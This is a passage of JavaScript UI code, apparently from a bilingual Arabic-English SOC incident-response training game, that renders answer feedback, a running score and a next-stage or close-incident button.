                el('strong', {}, chosenObj.correct ? (isAr ? 'قرار سليم: ' : 'Correct Decision: ') : (isAr ? 'تحذير محلل SOC: ' : 'SOC Warning: ')),
                el('span', {}, isAr ? chosenObj.feedbackAr : chosenObj.feedbackEn)
              )
            : null,
          hasAnswered
            ? el(
                'div',
                { className: 'cyber-card__footer' },
                el('span', { className: 'ret-note-text' }, isAr ? `التقييم الحالي: ${score}%` : `Current Score: ${score}%`),
                el(
                  'button',
                  { type: 'button', className: 'cyber-btn cyber-btn--primary ret-btn', onClick: handleNextStep },
                  el('span', {}, stepIdx < activeCase.steps.length - 1 ? (isAr ? 'المرحلة التالية' : 'Next Stage') : (isAr ? 'إنهاء وإصدار التقرير' : 'Close Incident & Report')),
                  createIcon(nextArrow)
                )
              )
            : null
        )
      )
    );

    refreshIcons();
  };

  draw();
  return root;
}